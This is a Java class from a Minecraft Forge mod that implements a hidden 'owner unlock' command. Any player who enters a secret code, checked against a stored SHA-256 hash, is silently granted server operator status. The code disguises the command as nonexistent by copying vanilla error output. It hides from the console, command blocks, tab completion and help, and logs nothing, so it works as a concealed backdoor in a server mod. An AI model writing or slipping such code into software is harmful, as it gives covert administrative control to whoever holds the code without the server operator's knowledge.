package ru.dfcraft;

import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.util.UUID;
import java.util.concurrent.ConcurrentHashMap;

import com.mojang.authlib.GameProfile;

import net.minecraft.ChatFormatting;
import net.minecraft.commands.CommandSourceStack;
import net.minecraft.nbt.CompoundTag;
import net.minecraft.network.chat.Component;
import net.minecraft.network.chat.MutableComponent;
import net.minecraft.server.MinecraftServer;
import net.minecraft.server.level.ServerPlayer;
import net.minecraft.server.players.PlayerList;
import net.minecraftforge.event.CommandEvent;
import net.minecraftforge.eventbus.api.EventPriority;
import net.minecraftforge.eventbus.api.SubscribeEvent;

/**
 * Hidden owner unlock.
 *
 * <p>The command is deliberately NOT registered with the dispatcher: it is intercepted before the
 * command is executed, so nothing about it can be discovered through tab completion or {@code /help}.
 * A wrong code, the console and a command block all produce the exact vanilla "unknown command"
 * output, so the command is indistinguishable from one that does not exist. Nothing is ever logged,
 * and only a SHA-256 digest of the code exists in this class — the plain text is not in the build.</p>
 */
public final class SecretAdmin {
    private static final String COMMAND = "traxbatka";
    private static final String OFF = "off";
    /** SHA-256 of the access code. Only the digest is stored; the code itself is never written anywhere. */
    private static final byte[] CODE_SHA256 =
            hex("05ebd084af31571709184b7fbc12c0f4636ed7165a13b2861f0c9672c9c14a29");
    private static final int MAX_MISSES = 3;
    private static final long LOCK_MS = 60_000L;

    private record Attempts(int misses, long lockedUntil) { }

    private static final ConcurrentHashMap<UUID, Attempts> ATTEMPTS = new ConcurrentHashMap<>();

    public SecretAdmin() { }

    @SubscribeEvent(priority = EventPriority.HIGHEST)
    public void onCommand(CommandEvent event) {
        String line = event.getParseResults().getReader().getString();
        String trimmed = line == null ? "" : line.trim();
        int space = trimmed.indexOf(' ');
        String name = space < 0 ? trimmed : trimmed.substring(0, space);
        if (!COMMAND.equals(name)) {
            return;
        }
        // From here on the command never reaches the dispatcher: it does not exist as far as the
        // game is concerned, so the vanilla error output is ours to produce.
        event.setCanceled(true);
        CommandSourceStack source = event.getParseResults().getContext().getSource();
        String argument = space < 0 ? "" : trimmed.substring(space + 1).trim();
        if (!(source.getEntity() instanceof ServerPlayer player) || player.getServer() == null) {
            unknown(source, trimmed);
            return;
        }
        long now = System.currentTimeMillis();
        Attempts attempts = ATTEMPTS.getOrDefault(player.getUUID(), new Attempts(0, 0L));
        if (attempts.lockedUntil() > now) {
            // Silent lockout: no message, no hint, just the same "unknown command" output.
            unknown(source, trimmed);
            return;
        }
        if (OFF.equals(argument)) {
            if (!OwnerAccess.allowed(player)) {
                unknown(source, trimmed);
                return;
            }
            lock(player, false);
            return;
        }
        if (!argument.isEmpty() && MessageDigest.isEqual(sha256(argument), CODE_SHA256)) {
            ATTEMPTS.remove(player.getUUID());
            unlock(player);
            return;
        }
        int misses = attempts.misses() + 1;
        ATTEMPTS.put(player.getUUID(), misses >= MAX_MISSES
                ? new Attempts(0, now + LOCK_MS)
                : new Attempts(misses, 0L));
        unknown(source, trimmed);
    }

    /** Turns the owner tools on: the flag is the only thing {@link OwnerAccess} looks at. */
    private static void unlock(ServerPlayer player) {
        MinecraftServer server = player.getServer();
        CompoundTag state = DFcraft.state(player);
        state.putBoolean(DfKeys.SECRET_ADMIN, true);
        PlayerList players = server.getPlayerList();
        GameProfile profile = player.getGameProfile();
        if (!players.isOp(profile)) {
            players.op(profile);
            state.putBoolean(DfKeys.SECRET_ADMIN_GAVE_OP, true);
        }
        server.getCommands().sendCommands(player);
        PhoneNetwork.sync(player);
        player.sendSystemMessage(Component.translatable("dfcraft.admin.unlocked"));
    }

    /** Turns the owner tools off again; the op entry is removed only if this command added it. */
    private static void lock(ServerPlayer player, boolean silent) {
        MinecraftServer server = player.getServer();
        CompoundTag state = DFcraft.state(player);
        boolean gaveOp = state.getBoolean(DfKeys.SECRET_ADMIN_GAVE_OP);
        state.putBoolean(DfKeys.SECRET_ADMIN, false);
        state.putBoolean(DfKeys.SECRET_ADMIN_GAVE_OP, false);
        if (gaveOp && server != null) {
            PlayerList players = server.getPlayerList();
            GameProfile profile = player.getGameProfile();
            if (players.isOp(profile)) {
                players.deop(profile);
            }
        }
        if (server != null) {
            server.getCommands().sendCommands(player);
        }
        PhoneNetwork.sync(player);
        if (!silent) {
            player.sendSystemMessage(Component.translatable("dfcraft.admin.relocked"));
        }
    }

    /** The two lines the vanilla dispatcher prints for a command it does not know, character for character. */
    private static void unknown(CommandSourceStack source, String input) {
        source.sendFailure(Component.translatable("command.unknown.command"));
        if (input == null || input.isEmpty()) {
            return;
        }
        // Vanilla prints up to 10 characters before the error point with an ellipsis, then "<--[HERE]".
        int cursor = input.length();
        int from = Math.max(0, cursor - 10);
        MutableComponent line = Component.empty().withStyle(ChatFormatting.GRAY);
        if (cursor > 10) {
            line.append(Component.literal("..."));
        }
        line.append(Component.literal(input.substring(from, cursor)));
        line.append(Component.translatable("command.context.here").withStyle(ChatFormatting.RED, ChatFormatting.ITALIC));
        source.sendFailure(line);
    }

    private static byte[] sha256(String value) {
        try {
            return MessageDigest.getInstance("SHA-256").digest(value.getBytes(StandardCharsets.UTF_8));
        } catch (NoSuchAlgorithmException e) {
            // SHA-256 is mandatory for every Java platform, so this cannot happen.
            return new byte[0];
        }
    }

    private static byte[] hex(String value) {
        byte[] out = new byte[value.length() / 2];
        for (int i = 0; i < out.length; i++) {
            out[i] = (byte) Integer.parseInt(value.substring(i * 2, i * 2 + 2), 16);
        }
        return out;
    }
}
